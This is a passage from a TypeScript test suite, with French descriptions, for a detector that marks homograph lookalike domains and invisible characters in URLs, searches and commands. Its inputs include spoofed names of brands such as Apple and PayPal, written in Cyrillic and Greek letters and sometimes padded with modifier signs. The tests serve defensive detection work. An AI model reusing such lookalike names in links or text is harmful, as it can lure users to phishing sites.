      "https://\u6ce8\u97f3\u3113\u3128.tw/", "https://sony-\u30bd\u30cb\u30fc.jp/", "https://lg-\uc804\uc790.com/",
      "https://qq-\u97f3\u4e50.com/", "\u30b9\u30fc\u30d1\u30fc.jp \u55b6\u696d\u6642\u9593"]) {
      expect(webCodes(text)).toEqual([])
    }
  })
})

describe("un signe ne change jamais le verdict d'un sosie : ceux de la liste fermée et ceux posés au bord se marquent avec "
  + "lui, et le nom se juge comme l'URL standard le lit (R159 de #603)", () => {
  const APPLE = "\u0430\u0440\u0440\u04cf\u0435"
  const APPLE_CODES = ["U+0430", "U+0440", "U+04CF", "U+0435"]
  const OPPO = "\u03bf\u03c1\u03c1\u03bf"

  it("un sosie entier suivi d'une apostrophe de modification se marque, l'apostrophe avec lui, et la liste des sources "
    + "l'avertit", () => {
    for (const text of [`https://${APPLE}\u02bc.com/`, `https://www.${APPLE}\u02bc.com/login`, `${APPLE}\u02bc.com`,
      `site:${APPLE}\u02bc.com`, `${APPLE}\u02bc.com login`, `${APPLE}\u02bc login`]) {
      expect(webCodes(text)).toEqual([...APPLE_CODES, "U+02BC"])
    }
    expect(webCodes(`\u02bc${APPLE} login`)).toEqual(["U+02BC", ...APPLE_CODES])
    expect(mixesAlphabets(hostWritten(`https://${APPLE}\u02bc.com/`) ?? "")).toBe(true)
  })

  it("un signe de la liste se juge comme absent, où qu'il soit dans le mot, et se marque avec lui", () => {
    expect(webCodes(`${APPLE.slice(0, 2)}\u02c7${APPLE.slice(2)} login`)).toEqual(["U+0430", "U+0440", "U+02C7", "U+04CF", "U+0435"])
    expect(webCodes(`${APPLE.slice(0, 2)}\u30fc${APPLE.slice(2)} login`)).toEqual(["U+0430", "U+0440", "U+30FC", "U+04CF", "U+0435"])
    // Un signe tel que l'URL le lit : la forme de présentation arabe qui se lit comme un tatweel suivi d'un signe qui se combine.
    expect(webCodes(`${APPLE}\ufe71 login`)).toEqual([...APPLE_CODES, "U+FE71"])
    // Sans sosie, rien ne se marque : le signe ne fait pas d'un mot latin un sosie.
    expect(webCodes("pay\u02c7pal login")).toEqual([])
  })

  it("deux écritures d'un même nom ont la même marque : le signe numéral grec se lit comme le prime", () => {
    const greek = webParts(`https://${OPPO}\u0374.com/`)
    const prime = webParts(`https://${OPPO}\u02b9.com/`)
    expect(webCodes(`https://${OPPO}\u0374.com/`)).toEqual(["U+03BF", "U+03C1", "U+0374"])
    expect(greek.filter((part) => part.kind === "unseen").map((part) => part.at)).toEqual([8, 9, 10, 11, 12])
    expect(prime.filter((part) => part.kind === "unseen").map((part) => part.at)).toEqual([8, 9, 10, 11, 12])
    // Le signe sonore demi-chasse, hors des kana, se marque avec le sosie.
    expect(webCodes(`https://${APPLE}\uff9e.com/`)).toEqual([...APPLE_CODES, "U+FF9E"])
  })

  it("un symbole que l'URL lit comme une lettre d'une autre écriture se marque avec l'étiquette qu'il mêle", () => {
    // Un a katakana cerclé, que l'URL lit comme le a katakana, après un nom cyrillique.
    expect(webCodes("https://\u0440\u0430\u0443\u0440\u0430\u32d0.com/")).toEqual(["U+0440", "U+0430", "U+0443", "U+32D0"])
  })

  it("un signe hors de son écriture, dans un nom latin, se marque : la liste des sources l'avertit", () => {
    expect(webCodes("https://pa\u02c7ypal.com/")).toEqual(["U+02C7"])
    expect(webCodes("https://paypal\u02cd.com/")).toEqual(["U+02CD"])
    expect(webCodes("pa\u02c7ypal.com")).toEqual(["U+02C7"])
    expect(mixesAlphabets("pa\u02c7ypal.com")).toBe(true)
  })

  it("un nom ukrainien qui tient l'apostrophe de modification se marque, comme Chromium le montre en xn--", () => {
    expect(webCodes("https://\u043c\u02bc\u044f\u0441\u043e.\u0443\u043a\u0440/")).toEqual(["U+043C", "U+02BC", "U+044F", "U+0441", "U+043E"])
    // Sans elle, le nom n'a pas de marque.
    expect(webCodes("https://\u043c\u044f\u0441\u043e.\u0443\u043a\u0440/")).toEqual([])
  })

  it("dans une recherche, un mot d'une seule lettre reste un mot de la langue : un signe à son bord n'y change rien", () => {
    expect(webCodes("\u0430\u02bc \u043b\u043e\u0433\u0438\u043d")).toEqual([])
    expect(webCodes("\u0430 \u043b\u043e\u0433\u0438\u043d")).toEqual([])
  })

  it("une ponctuation qui ouvre le mot d'une recherche ne décale pas les marques", () => {
    const parts = webParts("(\u0440\u0430\u0443\u0440\u0430\u4e28.com) \u0432\u0445\u043e\u0434")
    expect(parts[0]).toEqual({ kind: "text", at: 0, text: "(" })
    expect(parts.filter((part) => part.kind === "unseen").map((part) => part.at)).toEqual([1, 2, 3, 4, 5, 6])
  })

  it("un nom écrit seul après des blancs se marque à sa place", () => {
    const parts = webParts("  \u0440\u0430\u0443\u0440\u0430\u4e28.com")
    expect(parts[0]).toEqual({ kind: "text", at: 0, text: "  " })
    expect(parts.filter((part) => part.kind === "unseen").map((part) => part.at)).toEqual([2, 3, 4, 5, 6, 7])
  })
})

describe("aucun signe qu'Unicode rattache à quelques écritures ne fait perdre une marque à un sosie, ni l'avertissement de "
  + "la liste des sources (R159 de #603)", () => {
  // Chaque lettre commune ou héritée qui a des Script_Extensions, cherchée dans tout Unicode : celles que connaît le moteur
  // qui juge, sans liste à tenir à jour.
  const SIGNS: string[] = []
  for (let code = 0; code <= 0x10ffff; code++) {
    if (code >= 0xd800 && code <= 0xdfff) continue
    const char = String.fromCodePoint(code)
    if (/\p{L}/u.test(char) && /[\p{Script=Common}\p{Script=Inherited}]/u.test(char)
      && !/[\p{Script_Extensions=Common}\p{Script_Extensions=Inherited}]/u.test(char)) SIGNS.push(char)
  }
  const NAMES = ["\u0430\u0440\u0440\u04cf\u0435", "\u044c\u0456\u043f\u0430\u043f\u0441\u0435", "\u03bf\u03c1\u03c1\u03bf",
    "p\u0430ypal"]
  const FORMS: readonly ((name: string) => string)[] = [(name) => `https://${name}.com/`, (name) => `https://www.${name}.com/login`,
    (name) => `${name}.com`, (name) => `site:${name}.com`, (name) => `${name}.com login`]
  const marks = (text: string): number[] => webParts(text).filter((part) => part.kind === "unseen").map((part) => part.at)
  const warns = (text: string): boolean => {
    const host = hostWritten(text)
    return host !== null && (mixesAlphabets(host) || webCodes(unicodeHost(host)).length > 0)
  }

  it("en tient au moins les signes qu'on connaît", () => {
    expect(SIGNS).toEqual(expect.arrayContaining(["\u02bc", "\u0374", "\u30fc", "\u0640", "\u02c7", "\uff70", "\uff9e"]))
  })

  it.each(SIGNS.map((sign) => [codeOf(sign), sign]))("%s, au début, au milieu ou à la fin d'un sosie", (_, sign) => {
    for (const name of NAMES) {
      for (const at of [0, 2, Array.from(name).length]) {
        const signed = [...Array.from(name).slice(0, at), sign, ...Array.from(name).slice(at)].join("")
        for (const form of FORMS) {
          const before = marks(form(name))
          const offset = Array.from(form(name).slice(0, form(name).indexOf(name))).length + at
          const after = marks(form(signed))
          expect(after, form(signed)).toEqual(expect.arrayContaining(before.map((k) => (k >= offset ? k + 1 : k))))
          expect(before.length).toBeGreaterThan(0)
        }
        expect(warns(`https://${signed}.com/`), signed).toBe(true)
      }
    }
  })
})

describe("ce qui se rend en blanc se marque, avec la même liste partout : commande, adresse, texte d'une pull request, nom", () => {
  it.each([["U+1D159", "\u{1D159}"], ["U+FFFC", "\uFFFC"], ["U+E000", "\uE000"], ["U+F0000", "\u{F0000}"], ["U+10FFFD", "\u{10FFFD}"],
    ["U+16FE4", "\u{16FE4}"], ["U+0378", "\u0378"]])(
    "%s", (code, char) => {
      const text = `src/a${char}b.js`
      expect(unseenCodes(text)).toEqual([code])
      expect(webCodes(text)).toEqual([code])
      expect(textCodes(text)).toEqual([code])
      for (const parts of [commandParts(text), webParts(text), textParts(text)]) {
        expect(parts.filter((part) => part.kind === "unseen")).toEqual([{ kind: "unseen", at: 5, code }])
      }
    })
})
